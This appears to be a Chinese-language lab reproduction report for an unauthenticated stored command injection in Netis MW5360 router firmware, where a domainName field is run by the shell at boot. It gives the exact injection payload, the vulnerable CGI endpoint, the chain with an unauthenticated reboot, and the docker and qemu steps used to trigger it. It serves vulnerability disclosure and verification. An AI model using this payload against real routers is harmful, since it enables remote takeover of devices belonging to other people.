# VULN-mw5360-81-cmdinj-startup-domainname —— Netis MW5360 V1.0.1.7563 未授权 domainName 命令注入（cscripts startup.sh）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：厂商 `/bin/script/*.sh` 全是指向 `/bin/script/cscripts`（MIPS32-LE ELF，173.2 KB）的
  符号链接。`startup.sh` 分支 `call_startup`（0x4112c0，开机时由 `/etc/init.d/rcS` 第 50 行
  `/bin/script/startup.sh $restore_tag &` 拉起）把 MIB 的 `domainName`（oid 0x159，
  32 字节字符串）**放在单引号里**拼进
  `RunSystemCmd("echo '%s' > %s", domainName, "/proc/rtl_dnstrap/domain_name")`
  （0x41145c，`startup.c` 行 0x2c0）。`domainName` 里的单引号可结束引号串，后续由
  `/bin/sh` 解析执行 —— **CWE-78**（OS Command Injection）。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `time_set=1&domainName=';ls>/tmp/w7d81;#`（`skk_set` → `loop_set` 写入 MIB oid 0x159）。
  该值在设备启动（`/etc/init.d/rcS` → `startup.sh 1`）时被 `call_startup` 拼进 shell 命令，
  `echo '';ls>/tmp/w7d81;# ...` 直接执行 `ls`（重定向到 `/tmp/w7d81`）；同一 `skk_set`
  还存在未认证重启路径（`reboot_set=1`，见 VULN-mw5360-36）。全程不带 Cookie，
  `skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` 返回 `"login_flag":"0"`。
- 证据：
  - `evidence/VULN-mw5360-81-cmdinj-startup-domainname.pcap` —— 84 帧，47012 字节，sha256
    `f5596cd7efe3d2d9ff008f3d3734cba28c7190f309682996db7cab9ccd73b21a`，
    本次运行 nonce `RV-893b52d3e5608548f1215d1b`（PCAP 原始字节中出现 4 次，HTTP 请求头
    `X-Repro-Nonce` 携带）
  - `poc/vuln-mw5360-81-cmdinj-startup-domainname.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**
  （网络可达、无需认证、无需交互；命令以 cgi/启动脚本身份在路由器上执行）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。`skk_set.cgi` 在默认 MIB 下的未授权可达性与 VULN-mw5360-11、34、36 一致。
- **无需非默认配置**：容器出厂状态即可触发。
- **字段**：`domainName` 是 32 字节字符串（mib_table：oid 0x159，type 2，pMib+0x9c，
  size 0x20）。payload 17 字节 `';ls>/tmp/w7d81;#`，不截断、不含空格。
- **触发需要一次启动**：`call_startup` 只由 rcS 开机脚本调用（`/etc/init.d/rcS` 第 50 行），
  并且 `startup.sh` 需要 argv[1]（`$restore_tag`，rcS 第 16 行 `restore_tag=1` / 第 28 行
  `restore_tag=2`）——不带参数会 `lw ($argv)` 空指针崩。未认证重启路径是 `skk_set` 的
  `reboot_set` 表项（*同* VULN-mw5360-36 报告所述：0x419878 分支 → `RunSystemCmd("reboot")`）。
  PoC 不真的重启容器（lab 里重启不保留状态且耗时），而是按 rcS 的形态直接执行
  `/bin/script/startup.sh 1`。
- **lab 的 binfmt 限制（lab 特有，必须披露）**：本镜像容器里 vendor `startup.sh`（cscripts 的
  ELF，`e_ident[8]=1`）不能被 `/bin/sh` 直接 exec —— qemu-mipsel 的 binfmt_misc magic 要求
  `e_ident[8]=0`。PoC 因此直接用 qemu 执行同一个厂商脚本：

      docker exec <容器> /hostbin/busybox timeout 8 \
          /qemu-mipsel-static /bin/script/startup.sh 1

  容器通过 `docker ps --format '{{.Names}} {{.Ports}}'` 按端口反查得到；这是 lab 的
  观测/触发手段，不是攻击面的一部分。startup.sh 会进入 tty 探测循环（`Detecting tty devices`），
  busybox `timeout 8` 会把它杀掉；注入的 `echo` 在循环之前就已执行（已实测 8 秒内落盘）。
- **与 VULN-mw5360-27 / 36 的区别**：
  - VULN-27 同样是 `domainName` 字段，但 sink 在 `/bin/netis.cgi` 的 `QuickAfter`（0x416b34），
    在**设置时**由 cgi 直接拼命令 → 只修 QuickAfter 不修 startup.sh；
  - VULN-36 同在 `call_startup`，但用的是**另一个字段 deviceName** 和 **另一条命令**
    `hostname %s &`（0x4113f4，无引号）→ 只修 deviceName 不修本项；
  - 本项是 `call_startup` 0x41145c 的 `echo '%s' > /proc/rtl_dnstrap/domain_name`（单引号上下文），
    是存储在 MIB 里、开机才二次求值的注入点，需要单独修复（如删掉该命令或严格转义）。
- **影响边界**：命令以 netis.cgi / startup.sh 的进程身份运行（lab 里为 root/nobody 的 cgi 进程），
  可读写文件、启动进程；PoC 仅以 `ls` 落盘作为可观测证据。

## 3. 复现环境

- 镜像：`docker images` 自发现 `netis-mw5360:1.0.1.7563`
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 固件：Netis MW5360 V1.0.1.7563，`/bin/netis.cgi` sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`；
  `/bin/script/startup.sh` → `cscripts`
- 容器启动：

      docker run -itdP --name mw5360_w7d <镜像>
      PORT=$(docker port mw5360_w7d 80/tcp | sed 's/.*://')

- 验证器：`repro-verify.sh`（dumpcap 在 `lo0` 上按 `--capture-port $PORT` 被动抓包）
- 依赖：python3 标准库；docker CLI（lab 内 `docker exec` 触发 `/qemu-mipsel-static`）

## 4. 可重跑步骤

    cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
    export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH
    docker rm -f mw5360_w7d >/dev/null 2>&1
    IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
    docker run -itdP --name mw5360_w7d "$IMG"
    PORT=$(docker port mw5360_w7d 80/tcp | sed 's/.*://')
    REPRO_NONCE=RV-893b52d3e5608548f1215d1b \
      python3 poc/vuln-mw5360-81-cmdinj-startup-domainname.py --target http://127.0.0.1:$PORT
    bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-81-cmdinj-startup-domainname.py \
      --target http://127.0.0.1:$PORT --cve VULN-mw5360-81-cmdinj-startup-domainname \
      --iface lo0 --capture-port $PORT --max-secs 60

## 5. 判定依据

- 静态：
  - `call_startup` 0x4112c0：`apmib_get(0x15c, ...)` 0x411404、`apmib_get(0x159, fp+0x24)`
    0x411424；`RunSystemCmd("echo '%s' > %s", "startup.c", "call_startup", 0x2c0, fp+0x24,
    "/proc/rtl_dnstrap/domain_name")` 0x41145c（格式串 0x4260ac，路径 0x4260bc）。
  - MIB 描述表（libapmib.so）：oid 0x159 `domainName`，type 2，偏移 0x9c，size 0x20。
  - `/etc/init.d/rcS` 第 50 行 `/bin/script/startup.sh $restore_tag &`，第 16 行 `restore_tag=1`。
- 动态（本次运行 PCAP 绑定）：
  - 帧数 84，字节数 47012，sha256 `f5596cd7efe3d2d9ff008f3d3734cba28c7190f309682996db7cab9ccd73b21a`，
    nonce `RV-893b52d3e5608548f1215d1b` 在 PCAP 原始字节中出现 4 次。
  - `skk_set.cgi` 响应 `["SUCCESS"]`；`skk_get.cgi` `app=time` 回显
    `"domainName":"';ls>/tmp/w7d81;#"`（证明字段即 oid 0x159）。
  - 触发后容器内 `/tmp/w7d81` 存在，内容为 `ls` 输出的目录列表（`bin`、`dev`、`etc`、
    `home`、`hostbin`、`lib`、`root`、`tmp`、`usr`、`web` 等 124 字节）。
  - 触发前对照：良性值 `netis.cc` 跑 startup.sh 后 `/tmp/w7d81` 不存在；载荷写入但未跑
    startup.sh 时 `/tmp/w7d81` 不存在。

## 6. 对照表

| 步骤 | 输入 | 观测 | 结论 |
|---|---|---|---|
| 未认证 | 无 Cookie GET routerState | HTTP 200 `"login_flag":"0"` | 免认证可达 |
| 对照 1（良性） | `domainName=netis.cc` + 跑 startup.sh 1 | `/tmp/w7d81` 不存在 | 正常路径无执行 |
| 对照 2（存而不触发） | `domainName=';ls>/tmp/w7d81;#`，不跑 startup.sh | `/tmp/w7d81` 不存在 | 载荷未执行前无副作用 |
| 回读 | `skk_get.cgi?app=time` | `"domainName":"';ls>/tmp/w7d81;#"` | 字段绑定 oid 0x159 |
| 触发 | 跑 `startup.sh 1`（qemu-mipsel-static，timeout 8） | `/tmp/w7d81` 出现，内容为目录列表 | 引号闭合 + shell 执行（CWE-78 成立） |

## 7. 没测/边界

- 未在真机（非 qemu-user lab）上验证；lab 里 vendor 脚本由 qemu-mipsel-static 直接拉起
  （原因见 §2 的 binfmt 说明）。
- 未实际执行未认证重启（`reboot_set`）来验证"设置→重启→执行"的完整链；按 rcS 的形态直接
  执行了 `startup.sh 1`。重启依赖的分析见 VULN-mw5360-36 报告。
- 载荷仅证明 `ls > /tmp/w7d81`；未尝试把命令输出回传网络或写敏感路径。
- 未验证 `/proc/rtl_dnstrap/domain_name` 在真机上的写路径（lab 无该 proc 文件，但注入命令
  在该重定向之前就已用 `;` 分句执行）。

## 8. 参考

- 厂商固件 rootfs：`/bin/script/cscripts`（startup.sh → cscripts），`/etc/init.d/rcS`
- libapmib.so MIB 描述表：oid 0x159 `domainName`
- 插件验证器：`repro-verify.sh`（严格 PASS + nonce 绑定）
